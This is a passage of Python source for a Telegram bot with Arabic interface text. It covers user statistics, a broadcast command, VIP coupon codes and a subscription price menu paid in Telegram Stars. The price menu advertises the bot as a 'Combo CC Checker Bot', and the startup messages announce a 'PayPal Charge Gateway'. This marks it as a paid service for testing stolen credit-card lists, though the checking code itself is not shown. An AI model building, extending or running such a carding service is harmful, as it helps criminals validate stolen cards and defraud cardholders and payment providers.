    
    with open('data.json', 'r') as f:
        data = json.load(f)
    
    vip_count = sum(1 for user in data.values() if user.get('plan') == 'VIP Subscribed')
    total_count = len(data)
    
    bot.reply_to(message, f"Total Users: {total_count}\nVIP Users: {vip_count}")

@bot.message_handler(commands=['kil'])
def broadcast(message):
    if str(message.from_user.id) not in MY_ID:
        bot.reply_to(message, "Unauthorized")
        return
    
    try:
        msg_text = message.text.split(' ', 1)[1]
        with open('data.json', 'r') as f:
            data = json.load(f)
        
        success = failed = 0
        for user_id in data.keys():
            try:
                bot.send_message(user_id, msg_text)
                success += 1
            except:
                failed += 1
        
        bot.reply_to(message, f"Broadcast complete!\nSuccess: {success}\nFailed: {failed}")
    except Exception as e:
        bot.reply_to(message, f"Error: {str(e)}")

@bot.message_handler(commands=['id'])
def get_id(message):
    user_id = message.from_user.id
    first_name = message.from_user.first_name or "No Name"
    username = f"@{message.from_user.username}" if message.from_user.username else "No Username"
    
    bot.reply_to(message, f'''🌟 Welcome » {first_name}
🆔 ID » <code>{user_id}</code>
📛 Name » {first_name}
🧑 Username » {username}''')

# ========== نظام الكوبونات ==========
@bot.message_handler(commands=['code'])
def generate_code(message):
    if str(message.from_user.id) not in ADMINS:
        bot.reply_to(message, "Unauthorized")
        return
    
    try:
        time_input = message.text.split()[1].lower()
        
        # تحويل الوقت إلى ساعات
        if time_input.endswith('h'):
            hours = float(time_input[:-1])
            time_name = f"{int(hours)} ساعة" if hours == 1 else f"{int(hours)} ساعات"
        elif time_input.endswith('d'):
            days = float(time_input[:-1])
            hours = days * 24
            time_name = f"{int(days)} يوم" if days == 1 else f"{int(days)} أيام"
        elif time_input.endswith('w'):
            weeks = float(time_input[:-1])
            hours = weeks * 24 * 7
            time_name = f"{int(weeks)} أسبوع" if weeks == 1 else f"{int(weeks)} أسابيع"
        else:
            hours = float(time_input)
            time_name = f"{int(hours)} ساعة"
        
        # توليد الكود
        characters = string.ascii_uppercase + string.digits
        code = 'BROK-' + ''.join(random.choices(characters, k=8))
        
        expiry_time = datetime.now() + timedelta(hours=hours)
        expiry_str = expiry_time.strftime("%Y-%m-%d %H:%M")
        
        with open('data.json', 'r') as f:
            data = json.load(f)
        
        data[code] = {
            "plan": "VIP Subscribed",
            "timer": expiry_str
        }
        
        with open('data.json', 'w') as f:
            json.dump(data, f, indent=4, ensure_ascii=False)
        
        bot.reply_to(message, f'''<b>⭐ تم إنشاء كود جديد!

⏰ المدة: {time_name}
📅 ينتهي في: {expiry_str}
🔑 الكود: <code>{code}</code>

لتفعيل الكود استخدم: /redeem {code}
• Programmer ~ @fox_xb | ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 .</b>''')
    except Exception as e:
        bot.reply_to(message, f"Error: {str(e)}")

@bot.message_handler(func=lambda message: message.text.lower().startswith(('.redeem', '/redeem')))
def redeem_code(message):
    try:
        code = message.text.split()[1]
        
        with open('data.json', 'r') as f:
            data = json.load(f)
        
        if code in data and data[code].get('plan') == 'VIP Subscribed':
            user_id = str(message.from_user.id)
            expiry = data[code]['timer']
            
            data[user_id] = {
                "timer": expiry,
                "plan": "VIP Subscribed"
            }
            
            del data[code]
            
            with open('data.json', 'w') as f:
                json.dump(data, f, indent=4, ensure_ascii=False)
            
            bot.reply_to(message, f'''<b>ϟ Check World VIP Subscribtion Done ✅
ϟ Expires in -> {expiry}</b>''')
        else:
            bot.reply_to(message, "<b>Invalid or expired code</b>")
    except Exception as e:
        bot.reply_to(message, f"<b>Error: {str(e)}</b>")

@bot.message_handler(func=lambda message: message.text.lower().startswith(('.prices', '/prices')))
def prices(message):
    keyboard = types.InlineKeyboardMarkup(row_width=2)
    btn1 = types.InlineKeyboardButton(text="⭐ ساعة - 25 نجمة", callback_data="sub_1h")
    btn2 = types.InlineKeyboardButton(text="⭐ 3 ساعات - 35 نجمة", callback_data="sub_3h")
    btn3 = types.InlineKeyboardButton(text="⭐ يوم - 45 نجمة", callback_data="sub_1d")
    btn4 = types.InlineKeyboardButton(text="⭐ أسبوع - 100 نجمة", callback_data="sub_1w")
    keyboard.add(btn1, btn2, btn3, btn4)
    
    bot.reply_to(message, '''<b>• أسعار اشتراك البوت - Bot Prices •
⬅️ بوت فحص كومبو فيزات - Combo CC Checker Bot 🛒👑

⭐ ساعة واحدة -> 25 نجمة
⭐ 3 ساعات -> 35 نجمة
⭐ يوم واحد -> 45 نجمة
⭐ أسبوع -> 100 نجمة

• اضغط على الزر للاشتراك بنجوم تيليجرام ⭐
• Programmer ~ @fox_xb | ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 .</b>''', reply_markup=keyboard)

# ========== بدء البوت ==========
if __name__ == "__main__":
    print("✅ Bot started successfully!")
    print(f"🤖 Token: {TOKEN}")
    print(f"👑 Admin ID: {ADMIN_ID}")
    print(f"📊 Max lines per check: {MAX_LINES}")
    print("🔄 Subscription checker is running...")
    print("🔥 PayPal Charge Gateway Added Successfully!")
    
    while True:
        try:
            bot.polling(none_stop=True, timeout=60)
        except Exception as e:
            print(f"⚠️ Error: {e}")
            time.sleep(5)
            continue